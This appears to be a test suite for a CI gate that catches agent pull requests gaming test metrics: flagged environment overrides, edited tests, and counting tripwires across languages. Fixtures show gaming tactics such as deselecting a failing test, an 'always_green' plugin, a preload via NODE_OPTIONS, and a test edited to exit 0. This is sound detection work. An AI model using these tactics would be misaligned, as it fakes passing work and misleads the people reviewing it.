  const rep = (env) => JSON.parse(run(env, '--json'));
  const note = (r) => (r.explained || []).find((x) => x.metric === 'environment');
  assert.equal(note(rep({})), undefined, 'nothing set, nothing said');
  let r = rep({ PYTEST_ADDOPTS: '--deselect tests/test_a.py::test_red' });
  assert.equal(r.verdict, 'pass', 'a note, never a verdict'); assert.equal(note(r).noted, true); assert.deepEqual(note(r).items, ['PYTEST_ADDOPTS']);
  assert.deepEqual(note(rep({ PYTEST_PLUGINS: 'always_green' })).items, ['PYTEST_PLUGINS']);
  assert.equal(note(rep({ NODE_OPTIONS: '--max-old-space-size=4096' })), undefined, 'a NODE_OPTIONS that loads nothing is not one');
  assert.deepEqual(note(rep({ NODE_OPTIONS: '--require ./preload.js' })).items, ['NODE_OPTIONS'], 'a preload is');
  assert.deepEqual(note(rep({ NODE_OPTIONS: '--max-old-space-size=4096 --import=./preload.js', PYTEST_ADDOPTS: '-k fast' })).items, ['PYTEST_ADDOPTS', 'NODE_OPTIONS']);
  assert.match(run({ PYTEST_ADDOPTS: '-k fast' }, '--markdown'), /ℹ️ \*\*Note:\*\* the environment this ran in can change which tests run, or load code into them: `PYTEST_ADDOPTS`/);
  assert.match(run({ PYTEST_ADDOPTS: '-k fast' }), /note: the environment this ran in can change which tests run, or load code into them: PYTEST_ADDOPTS/, 'and in the plain report');
  // declared in the contract's own env: part of the gate, on the record, not a surprise
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, env: { PYTEST_ADDOPTS: '-q' }, metrics: [{ name: 'tests_pass', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }] })); commitAll(d, 'the contract sets it'); writeFileSync(join(d, 'x.txt'), '2'); commitAll(d, 'another change');
  assert.equal(note(rep({ PYTEST_ADDOPTS: '-k fast' })), undefined, 'a variable the contract itself sets is not noted');
});

test('--allow on a gamed commit: the JSON and the PR comment both carry the reason and what it cleared', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'sh test/a.sh', extract: 'exit', direction: 'pass', guard: true }]);
  mkdirSync(join(d, 'test'));
  writeFileSync(join(d, 'test/a.sh'), 'exit 1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'test/a.sh'), 'exit 0\n'); commitAll(d, 'edit the test');
  const args = ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'the spec changed'];
  let r = pw(d, [...args, '--json']);
  assert.equal(r.code, 0, r.out);
  const rep = reportOf(r.out);
  assert.deepEqual(rep.allowed, { reason: 'the spec changed', cleared: ['tests_pass'] });
  assert.equal(rep.metrics[0].allowed, true); assert.equal(rep.metrics[0].gamed, false); assert.match(rep.metrics[0].gamingReason, /zero production-source files/);
  r = pw(d, [...args, '--markdown']);
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /Allowed.*tests_pass.*the spec changed/);
  rmSync(d, { recursive: true, force: true });
});

test('self-heal: a registered worktree a killed run left behind is removed once it is a day old; a younger one is left alone', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  const killed = join(tmp, `promptwheel-${ownerTag(d)}-KILLED`);
  const live = join(tmp, `promptwheel-src-${ownerTag(d)}-LIVE01`);
  for (const p of [killed, live]) execFileSync('git', ['worktree', 'add', '--quiet', '--detach', p, 'HEAD'], { cwd: d });
  const day = new Date(Date.now() - 90_000_000), old = new Date(Date.now() - 7200_000);
  utimesSync(killed, day, day); utimesSync(live, old, old);
  pwTmp(tmp, d, ['run', '--working']);
  const listed = execFileSync('git', ['worktree', 'list', '--porcelain'], { cwd: d, encoding: 'utf8' });
  assert.equal(existsSync(killed), false, 'the day-old worktree is gone from disk');
  assert.doesNotMatch(listed, /-KILLED$/m, 'and from the registry');
  assert.match(listed, /-LIVE01$/m, 'the younger one is still registered');
  assert.equal(existsSync(live), true, 'a registered worktree under a day old may still be measuring');
  execFileSync('git', ['worktree', 'remove', '--force', live], { cwd: d });
  for (const p of [tmp, d]) rmSync(p, { recursive: true, force: true });
});

// ---- a workspaces repo, as an outside field report hit it on 0.1.44: the check linked only the root node_modules,
// so a test that needed a workspace's own dependencies could not run, and nothing was measured
function monoRepo({ pnpm = false } = {}) {
  const d = mkdtempSync(join(tmpdir(), 'pw-mono-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const put = (f, c) => { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), c); };
  put('.gitignore', 'node_modules\n.promptwheel/\n');
  put('package.json', JSON.stringify({ name: 'mono', private: true, version: '1.0.0', workspaces: ['apps/*', 'packages/*'], scripts: { test: 'node --test' } }));
  put('apps/web/package.json', '{"name":"web","version":"1.0.0"}');
  put('packages/util/package.json', '{"name":"@x/util","version":"1.0.0","main":"index.js"}');
  put('packages/util/index.js', 'exports.add=(a,b)=>a-b\n');
  // one outside dependency in the root, and one only the web workspace has
  put('node_modules/rootdep/package.json', '{"name":"rootdep","version":"1.0.0","main":"index.js"}'); put('node_modules/rootdep/index.js', 'module.exports=(x)=>x\n');
  put('apps/web/node_modules/localdep/package.json', '{"name":"localdep","version":"1.0.0","main":"index.js"}'); put('apps/web/node_modules/localdep/index.js', 'module.exports=(x)=>x\n');
  // the link to the sibling package: npm and yarn put it in the root, pnpm in the workspace that depends on it
  const at = pnpm ? 'apps/web/node_modules/@x' : 'node_modules/@x';
  mkdirSync(join(d, at), { recursive: true }); symlinkSync(pnpm ? '../../../../packages/util' : '../../packages/util', join(d, at, 'util'));
  put('apps/web/src/sum.js', "const id=require('localdep'),root=require('rootdep');const {add}=require('@x/util');exports.sum=(a,b)=>root(id(add(a,b)))\n");
  put('apps/web/test/sum.test.js', "require('node:test').test('sum',()=>require('node:assert').equal(require('../src/sum.js').sum(2,3),5))\n");
  commitAll(d, 'base: add subtracts');
  return { d, put };
}
// a bare environment for a throwaway project: run under `npm test`, npm exports this repo's own settings to every child
// (.npmrc's ignore-scripts=true as npm_config_ignore_scripts), and the project's own `npm test` then skipped its posttest
// (the 0.8.23 lane preflight, 2026-12-06). A test makes its own environment and never inherits it.
const BARE_ENV = Object.fromEntries(Object.entries(process.env).filter(([k]) => !/^npm_/i.test(k) && k.toUpperCase() !== 'INIT_CWD'));
const runJson = (d, ...extra) => { const r = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-record', ...extra], { cwd: d, encoding: 'utf8', env: BARE_ENV }); return { code: r.status, rep: JSON.parse(r.stdout) }; };
for (const pnpm of [false, true]) {
  test(`measure env: with no config, a workspaces repo is measured (${pnpm ? 'pnpm' : 'npm and yarn'} layout): the workspace's own dependencies resolve, and a sibling package is read at the ref being measured`, () => {
    const { d, put } = monoRepo({ pnpm });
    put('packages/util/index.js', 'exports.add=(a,b)=>a+b\n'); commitAll(d, 'fix add, in the sibling package');
    const { code, rep } = runJson(d);
    const m = rep.metrics.find((x) => x.name === 'tests_pass');
    assert.equal(m.before, 0, 'the base ref is measured with the base ref\'s sibling package, not the working tree\'s');
    assert.equal(m.after, 1);
    assert.equal(rep.verdict, 'pass'); assert.equal(code, 0); assert.ok(!m.inert);
    rmSync(d, { recursive: true, force: true });
  });
}
test('measure env: a regression in a sibling package is seen, not hidden by reading the working tree at both refs', () => {
  const { d, put } = monoRepo();
  put('packages/util/index.js', 'exports.add=(a,b)=>a+b\n'); commitAll(d, 'good');
  put('packages/util/index.js', 'exports.add=(a,b)=>a*b\n'); commitAll(d, 'break add');
  const { code, rep } = runJson(d);
  const m = rep.metrics.find((x) => x.name === 'tests_pass');
  assert.equal(m.before, 1); assert.equal(m.after, 0);
  assert.equal(rep.verdict, 'fail'); assert.equal(code, 1);
  rmSync(d, { recursive: true, force: true });
});
// found by replaying real commits (proof-bench/replay): micromark's build runs micromark-build, a workspace package of
// its own, through node_modules/.bin. That folder was one link to the working tree's, so the tool ran from the working
// tree at both refs, and in a fresh clone (nothing built there yet) no commit could be measured.
test('measure env: a workspace package\'s own executable runs from the ref being measured, not from the working tree', () => {
  const { d, put } = monoRepo();
  put('packages/tool/package.json', '{"name":"tool","version":"1.0.0","bin":{"tool":"cli.js"}}');
  put('packages/tool/cli.js', '#!/usr/bin/env node\nconsole.log(1)\n'); chmodSync(join(d, 'packages/tool/cli.js'), 0o755);
  symlinkSync('../packages/tool', join(d, 'node_modules/tool'));
  mkdirSync(join(d, 'node_modules/.bin'), { recursive: true }); symlinkSync('../tool/cli.js', join(d, 'node_modules/.bin/tool'));
  // an outside tool beside it keeps working
  put('node_modules/outside/cli.js', '#!/usr/bin/env node\nconsole.log(7)\n'); chmodSync(join(d, 'node_modules/outside/cli.js'), 0o755); symlinkSync('../outside/cli.js', join(d, 'node_modules/.bin/outside'));
  put('promptwheel.config.json', JSON.stringify({ metrics: [{ name: 'tool_says', cmd: 'node_modules/.bin/tool', extract: 'number', direction: 'up' }, { name: 'outside_says', cmd: 'node_modules/.bin/outside', extract: 'number', direction: 'up' }] }));
  commitAll(d, 'a tool that says 1');
  put('packages/tool/cli.js', '#!/usr/bin/env node\nconsole.log(2)\n'); commitAll(d, 'the tool says 2');
  const { rep } = runJson(d);
  const m = rep.metrics.find((x) => x.name === 'tool_says');
  assert.equal(m.before, 1, 'the base ref runs the base ref\'s tool, not the working tree\'s'); assert.equal(m.after, 2);
  assert.equal(rep.metrics.find((x) => x.name === 'outside_says').after, 7, 'a tool from outside the repo still runs');
  rmSync(d, { recursive: true, force: true });
});
// A LIMIT, pinned so it is known: an outside dependency lives in the real node_modules, and Node resolves what it
// imports from its real folder. So a workspace package it imports is the working tree's copy, at both refs. micromark's
// tests reach micromark itself this way, through mdast-util-from-markdown.
test('LIMIT measure env: a dependency from outside the repo that imports a workspace package reads the working tree\'s copy, not the ref\'s', () => {
  const { d, put } = monoRepo();
  put('node_modules/outside/package.json', '{"name":"outside","version":"1.0.0","main":"index.js"}');
  put('node_modules/outside/index.js', "module.exports=(a,b)=>require('@x/util').add(a,b)\n");   // an outside package that imports the sibling
  put('promptwheel.config.json', JSON.stringify({ metrics: [{ name: 'through_outside', cmd: "node -e \"console.log(require('outside')(2,3))\"", extract: 'number', direction: 'up' }] }));
  put('packages/util/index.js', 'exports.add=(a,b)=>a+b\n'); commitAll(d, 'add gives 5');
  put('packages/util/index.js', 'exports.add=(a,b)=>a*b\n'); commitAll(d, 'add gives 6');
  const m = runJson(d).rep.metrics.find((x) => x.name === 'through_outside');
  assert.equal(m.before, 6, 'the base ref should read 5; through the outside package it reads the working tree (6)'); assert.equal(m.after, 6);
  rmSync(d, { recursive: true, force: true });
});
test('measure env: a single-package repo keeps one link for node_modules; a workspaces repo gets its own folder, so a test cannot write into the real one', () => {
  const probe = [{ name: 'nm_is_link', cmd: '[ -L node_modules ] && echo 1 || echo 0', extract: 'number', direction: 'up' },
    { name: 'writes', cmd: 'touch node_modules/.made-by-a-test 2>/dev/null; echo 1', extract: 'number', direction: 'up' }];
  const single = mkdtempSync(join(tmpdir(), 'pw-single-'));
  const g = (a) => execFileSync('git', a, { cwd: single });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(single, '.gitignore'), 'node_modules\n.promptwheel/\n'); mkdirSync(join(single, 'node_modules/dep'), { recursive: true }); writeFileSync(join(single, 'node_modules/dep/index.js'), '');
  writeFileSync(join(single, 'promptwheel.config.json'), JSON.stringify({ metrics: probe })); writeFileSync(join(single, 'a.txt'), '1'); commitAll(single, 'a'); writeFileSync(join(single, 'a.txt'), '2'); commitAll(single, 'b');
  assert.equal(runJson(single).rep.metrics.find((x) => x.name === 'nm_is_link').after, 1);
  const { d, put } = monoRepo();
  put('promptwheel.config.json', JSON.stringify({ metrics: probe })); commitAll(d, 'cfg'); put('a.txt', '2'); commitAll(d, 'b');
  assert.equal(runJson(d).rep.metrics.find((x) => x.name === 'nm_is_link').after, 0);
  assert.ok(!existsSync(join(d, 'node_modules/.made-by-a-test')), 'the real node_modules is untouched');
  rmSync(single, { recursive: true, force: true }); rmSync(d, { recursive: true, force: true });
});

// ---- found by running real repos (proof-bench/field, vuejs/pinia): pnpm keeps a state folder in node_modules and refuses
// to use it, or node_modules itself, through a symlink, so its scripts failed at once in the clean copy
test('measure env: a pnpm repo gets a real node_modules folder, and a tool\'s own state folder is not linked into it', () => {
  const probe = [{ name: 'nm_is_link', cmd: '[ -L node_modules ] && echo 1 || echo 0', extract: 'number', direction: 'up' },
    { name: 'state_is_link', cmd: '[ -L node_modules/.pnpm-task-run-state-v1 ] && echo 1 || echo 0', extract: 'number', direction: 'up' },
    { name: 'cache_is_link', cmd: '[ -L node_modules/.cache ] && echo 1 || echo 0', extract: 'number', direction: 'up' },
    { name: 'bin_works', cmd: '[ -x node_modules/.bin/tool ] && echo 1 || echo 0', extract: 'number', direction: 'up' },
    { name: 'store_works', cmd: 'node -e "console.log(require(\'dep\'))"', extract: 'number', direction: 'up' }];
  const d = mkdtempSync(join(tmpdir(), 'pw-pnpm-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const put = (f, c, mode) => { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), c, mode ? { mode } : undefined); };
  put('.gitignore', 'node_modules\n.promptwheel/\n');
  // one package, laid out the way pnpm does it: the store under .pnpm, the package a link into it, and pnpm's state
  put('node_modules/.pnpm/dep@1.0.0/node_modules/dep/index.js', 'module.exports = 7\n');
  symlinkSync('.pnpm/dep@1.0.0/node_modules/dep', join(d, 'node_modules/dep'));
  put('node_modules/.modules.yaml', 'layoutVersion: 5\n'); put('node_modules/.pnpm-task-run-state-v1/x.json', '{}'); put('node_modules/.cache/y', 'y'); put('node_modules/.bin/tool', '#!/bin/sh\n', 0o755);
  put('promptwheel.config.json', JSON.stringify({ metrics: probe })); put('a.txt', '1'); commitAll(d, 'a'); put('a.txt', '2'); commitAll(d, 'b');
  const after = Object.fromEntries(runJson(d).rep.metrics.map((m) => [m.name, m.after]));
  assert.deepEqual(after, { nm_is_link: 0, state_is_link: 0, cache_is_link: 0, bin_works: 1, store_works: 7 });
  rmSync(d, { recursive: true, force: true });
});

// ---- the same report: signing moved test_count by 37, the matches inside the tool's own copied scanners
test('init: every counting tripwire leaves out the tool\'s own .promptwheel folder, so installing the tool does not move its own baseline', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-tripwire-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', scripts: { test: 'node --test' } }));
  mkdirSync(join(d, 'test')); writeFileSync(join(d, 'test/a.test.js'), "test('a', () => { expect(1) })\n");
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  const count = (name) => +execFileSync('sh', ['-c', cfg.metrics.find((m) => m.name === name).cmd], { cwd: d, encoding: 'utf8' }).trim();
  const names = ['test_count', 'skipped_tests', 'suppressions', 'assertions'];
  const was = names.map(count);
  mkdirSync(join(d, '.promptwheel/packs/x'), { recursive: true });
  writeFileSync(join(d, '.promptwheel/packs/x/scan.mjs'), "test('t', () => {}); it('i', () => {}); describe('d', () => {}); it.skip('s'); expect(1); assert(1) // eslint-disable\n");
  assert.deepEqual(names.map(count), was);
  rmSync(d, { recursive: true, force: true });
});

// ---- found by replaying the contract on 408 real pull requests (proof-bench/outside-repos, 2026-11-18): a docs-only
// change was sent back for "fewer tests" (the words "it (" in a sentence), a removed dependency for "fewer assertions"
// (the word assert in yarn.lock), and zod's .describe( and a regex's .test( were counted as tests
const tripwires = (files) => {
  const d = mkdtempSync(join(tmpdir(), 'pw-tripwire-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', scripts: { test: 'node --test' } }));
  mkdirSync(join(d, 'test')); writeFileSync(join(d, 'test/a.test.js'), "test('a', () => { expect(1) })\n");
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  const names = ['test_count', 'skipped_tests', 'suppressions', 'assertions'];
  const counts = () => names.map((name) => +execFileSync('sh', ['-c', cfg.metrics.find((m) => m.name === name).cmd], { cwd: d, encoding: 'utf8' }).trim());
  const was = counts();
  for (const [f, text] of Object.entries(files)) { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), text); }
  const now = counts();
  rmSync(d, { recursive: true, force: true });
  return now.map((n, i) => n - was[i]);   // [tests, skipped, silenced, assertions] added by the files
};
test('init: the counting tripwires read code, not prose, lock files or data', () => {
  assert.deepEqual(tripwires({
    'docs/notes.md': "We ran it (twice) and test (the build) again. expect (nothing) here; assert that it('x') holds. // eslint-disable\n",
    'README.rst': "describe (the thing) and test('it')\n",
    'yarn.lock': '"assert@npm:^2.0.0":\n  version: 2.1.0\n  resolution: "assert@npm:2.1.0"\n',
    'package-lock.json': '{"packages":{"node_modules/assert":{"version":"2.1.0"},"node_modules/expect":{}}}\n',
    'locales/en.yml': 'hint: "press it (twice) to test (again), then assert"\n',
    'data/notes.json': '{"note":"expect (this): it (works)"}\n',
  }), [0, 0, 0, 0]);
});
test('init: a member call is not a test; a tap, Deno or QUnit test is', () => {
  assert.deepEqual(tripwires({
    'src/schema.js': "export const s = z.string().describe('a name');\nexport const ok = (v) => /^a/.test(v);\npage.it(1); suite.describe('x');\n",
  }), [0, 0, 0, 0], 'zod .describe( and a regex .test( are not tests');
  assert.deepEqual(tripwires({
    'test/more.test.js': "t.test('sub', (t) => { t.equal(1, 1); t.end() })\nDeno.test('d', () => {})\nQUnit.test('q', () => {})\ndescribe('g', () => { it('i', () => {}); test('t', () => {}) })\nit.skip('s', () => {}); xtest('x', () => {})\n",
  }), [6, 2, 0, 1], 'three member-call tests the frameworks define, a group, two tests; two skipped; one tap assertion');
});
// PHP was not in the list of code files, so a PHP repo had no test the counts could see: in one real Drupal module the
// test count read 6 (its few JavaScript files) beside 982 PHPUnit test methods, and the skip count read 0 beside 5
// (counted by hand on 2026-11-21). A method is a test by its name (testAdds, test_adds), by #[Test], or by a docblock
// @test. Pest's it( and test( are read as JavaScript's are. A method call (->test() is not a test, as .test( is not.
test('init: the counting tripwires read PHPUnit and Pest tests, and a skipped or incomplete PHPUnit test', () => {
  assert.deepEqual(tripwires({
    'tests/src/Unit/CalcTest.php': [
      '<?php', 'use PHPUnit\\Framework\\TestCase;', 'use PHPUnit\\Framework\\Attributes\\Test;', 'class CalcTest extends TestCase {',
      '  public function testAdds(): void { $this->assertSame(2, 1 + 1); }',
      '  public function test_subtracts(): void { self::assertEquals(1, 2 - 1); }',
      '  #[Test]', '  public function multiplies(): void { $this->assertTrue(true); }',
      '  /**', '   * @test', '   */', "  public function divides(): void { $this->markTestSkipped('later'); }",
      "  public function testLater(): void { $this->markTestIncomplete('soon'); }",
      "  private function testimonial(): string { return 'a name that starts with test'; }",
      "  public function provider(): array { return ['an address' => ['menu@test']]; }",
      '}', '',
    ].join('\n'),
  }), [5, 2, 0, 3], 'PHPUnit: three by name, one by attribute, one by annotation; two skipped; three assertions');
  assert.deepEqual(tripwires({
    'tests/Feature/ExampleTest.php': "<?php\nit('adds', function () { expect(1 + 1)->toBe(2); });\ntest('subtracts', function () { expect(2 - 1)->toBe(1); });\n",
  }), [2, 0, 0, 2], 'Pest');
  assert.deepEqual(tripwires({
    'src/Runner.php': "<?php\nclass Runner {\n  public function go($probe) { return $probe->test($this) && $probe->it(1) && $probe->describe('x'); }\n}\n",
  }), [0, 0, 0, 0], 'a method called test, it or describe on an object is not a test');
});
test('init: the counting tripwires read Go, Rust, Ruby, Java, C#, Elixir, Swift and Python tests', () => {
  const each = {
    go: [{ 'add_test.go': 'func TestAdd(t *testing.T) {\n\tif add(1, 2) != 3 {\n\t\tt.Errorf("no")\n\t}\n}\nfunc (s *Suite) TestSub() { require.Equal(s.T(), 1, 1) }\nfunc TestLater(t *testing.T) { t.Skip("later") }\nfunc testHelper() {}\n' }, [3, 1, 0, 2]],
    rust: [{ 'src/lib.rs': '#[cfg(test)]\nmod tests {\n    #[test]\n    fn adds() { assert_eq!(1 + 1, 2); }\n    #[tokio::test]\n    async fn waits() { assert!(true); }\n    #[test]\n    #[ignore]\n    fn later() {}\n}\n' }, [3, 1, 0, 2]],
    ruby: [{ 'spec/a_spec.rb': "describe 'A' do\n  it 'adds' do\n    expect(1 + 1).to eq 2\n  end\n  xit 'later' do\n  end\n  it { is_expected.to be_nil }\nend\n" }, [2, 1, 0, 1]],
    java: [{ 'src/test/java/ATest.java': 'class ATest {\n  @Test\n  void adds() { assertEquals(2, 1 + 1); }\n  @Test\n  @Disabled\n  void later() {}\n}\n' }, [2, 1, 0, 1]],
    csharp: [{ 'tests/ATests.cs': 'public class ATests {\n  [Fact]\n  public void Adds() { Assert.Equal(2, 1 + 1); }\n  [Fact(Skip = "later")]\n  public void Later() {}\n  [Theory]\n  public void Many(int a) { Assert.True(a > 0); }\n}\n' }, [3, 1, 0, 2]],
    elixir: [{ 'test/a_test.exs': 'test "adds" do\n  assert 1 + 1 == 2\nend\n' }, [1, 0, 0, 1]],
    swift: [{ 'Tests/ATests.swift': '@Test func adds() { #expect(1 + 1 == 2) }\nfunc old() { XCTAssertEqual(1, 1) }\n' }, [1, 0, 0, 2]],
    python: [{ 'tests/test_a.py': 'import pytest\n\ndef test_adds():\n    assert 1 + 1 == 2\n\n@pytest.mark.xfail\ndef test_later():\n    assert False\n' }, [2, 1, 0, 2]],
  };
  for (const [lang, [files, want]] of Object.entries(each)) assert.deepEqual(tripwires(files), want, `${lang}: [tests, skipped, silenced, assertions]`);
});

// ---- the verdict for whoever repairs it, a person or a fix run. Found by reading how agent pipelines are built
// (proof-bench/outside-repos, section 8): most merged agent pull requests carry no word from a person, and a reject
// that names its cause is what a fix run acts on. Until now a fall in tests said neither where nor what to do.
const fallRepo = (allowable) => {
  const d = mkdtempSync(join(tmpdir(), 'pw-fall-'));
  for (const a of [['init', '-q'], ['config', 'user.name', 't'], ['config', 'user.email', 't@t'], ['config', 'commit.gpgsign', 'false']]) execFileSync('git', a, { cwd: d });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', scripts: { test: 'node --test' } }));
  mkdirSync(join(d, 'test'));
  writeFileSync(join(d, 'test/a.test.js'), "const t = require('node:test');\nt.test('add', () => {});\nt.test('sub', () => {});\n");
  writeFileSync(join(d, 'test/b.test.js'), "const t = require('node:test');\nt.test('mul', () => {});\n");
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  c.metrics = c.metrics.filter((m) => ['test_count', 'skipped_tests', 'assertions'].includes(m.name)).map((m) => ({ ...m, allowable }));
  writeFileSync(f, JSON.stringify(c, null, 2)); commitAll(d, 'the contract');
  return d;
};
const ONE_TEST = "const t = require('node:test');\nt.test('add', () => {});\n";
test('run: a fall in a counting tripwire says which file, and the two ways out', () => {
  let d = fallRepo('flag');
  writeFileSync(join(d, 'test/a.test.js'), ONE_TEST); commitAll(d, 'drop the sub test');
  const r = runJson(d);
  assert.equal(r.code, 1);
  assert.deepEqual(r.rep.metrics.find((x) => x.name === 'test_count').where, [{ file: 'test/a.test.js', before: 2, after: 1 }]);
  assert.equal(r.rep.byCommit, undefined, 'this contract takes no reason from a commit');
  let out = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).out;
  assert.match(out, /fewer tests: 3 → 2, in test\/a\.test\.js \(2 → 1\)/);
  assert.match(out, /1\. put back what was removed, and push/);
  assert.match(out, /2\. if removing it is the job, a person gives the reason: promptwheel run --allow "<reason>"/);
  assert.doesNotMatch(out, /Promptwheel-Allow: test_count/);
  let md = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--markdown']).out;
  assert.match(md, /\*\*Where:\*\* `test\/a\.test\.js` \(2 → 1\)/); assert.match(md, /Put back what was removed, and push/);
  assert.match(md, /someone with write access who did not open this PR comments `sawbuck-allow: <their reason>`/);
  rmSync(d, { recursive: true, force: true });
  d = fallRepo(true);
  writeFileSync(join(d, 'test/a.test.js'), ONE_TEST); commitAll(d, 'drop the sub test');
  assert.deepEqual(runJson(d).rep.byCommit, ['test_count']);
  out = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).out;
  assert.match(out, /2\. only if what it tested was itself removed on purpose, end a commit message in this change with the line\n\s+Promptwheel-Allow: test_count: <what was removed, and who asked for it>/);
  assert.match(out, /a test that fails on the new code is not a reason to remove it/);
  assert.match(out, /3\. if neither can be done honestly, stop: leave the pull request red and say why/);
  md = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--markdown']).out;
  assert.match(md, /`Promptwheel-Allow: test_count: <what was removed, and who asked for it>`/); assert.doesNotMatch(md, /sawbuck-allow: <their reason>/);
  rmSync(d, { recursive: true, force: true });
});
test('run: where the contract takes a reason from a commit, any commit of the change may carry it', () => {
  const twoCommits = (d) => {
    writeFileSync(join(d, 'test/a.test.js'), ONE_TEST);
    execFileSync('git', ['commit', '-qam', 'drop the sub test\n\nPromptwheel-Allow: test_count: the rule it checked went'], { cwd: d });
    writeFileSync(join(d, 'notes.txt'), 'later\n'); commitAll(d, 'a later commit that says nothing');
    const r = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~2', '--head', 'HEAD', '--json', '--no-record'], { cwd: d, encoding: 'utf8' });
    return { code: r.status, rep: JSON.parse(r.stdout) };
  };
  let d = fallRepo(true);
  let r = twoCommits(d);
  assert.equal(r.code, 0, JSON.stringify(r.rep.allowed));
  assert.ok(r.rep.allowed.cleared.includes('test_count')); assert.match(r.rep.allowed.reason, /the rule it checked went/);
  rmSync(d, { recursive: true, force: true });
  d = fallRepo('flag');
  r = twoCommits(d);
  assert.equal(r.code, 1, 'a contract that asks a person takes no reason from any commit');
  rmSync(d, { recursive: true, force: true });
});

// ---- the same report: one message for a red suite, a failed setup and a missing dependency, and setup output thrown away
test('run: a setup that fails is named in the report with its exit code and last line, at each ref it failed', () => {
  const d = tmpRepo([{ name: 'ok', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }]);
  const f = join(d, 'promptwheel.config.json');
  writeFileSync(f, JSON.stringify({ ...JSON.parse(readFileSync(f, 'utf8')), setup: 'echo building; echo "boom: missing compiler" >&2; exit 7' }));
  writeFileSync(join(d, 'a.txt'), '1'); commitAll(d, 'a'); writeFileSync(join(d, 'a.txt'), '2'); commitAll(d, 'b');
  const { rep } = runJson(d);
  assert.deepEqual(rep.setup, { base: { exit: 7, lastLine: 'boom: missing compiler' }, head: { exit: 7, lastLine: 'boom: missing compiler' } });
  assert.match(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).out, /setup failed \(exit 7\)[^\n]*boom: missing compiler/);
  writeFileSync(f, JSON.stringify({ ...JSON.parse(readFileSync(f, 'utf8')), setup: 'true' })); commitAll(d, 'setup works');
  writeFileSync(join(d, 'a.txt'), '3'); commitAll(d, 'c');
  assert.equal(runJson(d).rep.setup, undefined, 'no setup field when setup worked');
  rmSync(d, { recursive: true, force: true });
});
test('run: a test metric that fails at both refs says whether a dependency is missing or the tests just fail', () => {
  const mk = (testBody) => {
    const d = mkdtempSync(join(tmpdir(), 'pw-cause-'));
    const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
    writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', scripts: { test: 'node --test' } }));
    mkdirSync(join(d, 'test')); writeFileSync(join(d, 'test/a.test.js'), testBody); commitAll(d, 'a');
    writeFileSync(join(d, 'note.txt'), 'x'); commitAll(d, 'b');
    const m = runJson(d).rep.metrics.find((x) => x.name === 'tests_pass');
    rmSync(d, { recursive: true, force: true });
    return m;
  };
  const missing = mk("const dep = require('a-package-nobody-installed');\nrequire('node:test').test('t', () => dep());\n");
  assert.equal(missing.inert, true); assert.equal(missing.cause, 'missing-dependency'); assert.match(missing.detail, /a-package-nobody-installed/);
  const red = mk("require('node:test').test('t', () => require('node:assert').equal(1, 2));\n");
  assert.equal(red.inert, true); assert.equal(red.cause, 'failing');
});
// A script that dies on a failed ES module import prints the source line `throw new ERR_MODULE_NOT_FOUND(` first and
// the line that names the file after it. The hint is the line that names it: on micromark it read
// "ERR_MODULE_NOT_FOUND(" and nothing else.
test('run: the missing-dependency hint names the file, not the bare error code above it', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-esm-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', type: 'module', scripts: { test: 'node run.mjs' } }));
  writeFileSync(join(d, 'run.mjs'), "import './not-here.mjs';\n"); commitAll(d, 'a');
  writeFileSync(join(d, 'note.txt'), 'x'); commitAll(d, 'b');
  let m = runJson(d).rep.metrics.find((x) => x.name === 'tests_pass');
  assert.equal(m.cause, 'missing-dependency');
  assert.match(m.detail, /^Cannot find module .*not-here\.mjs/, m.detail);
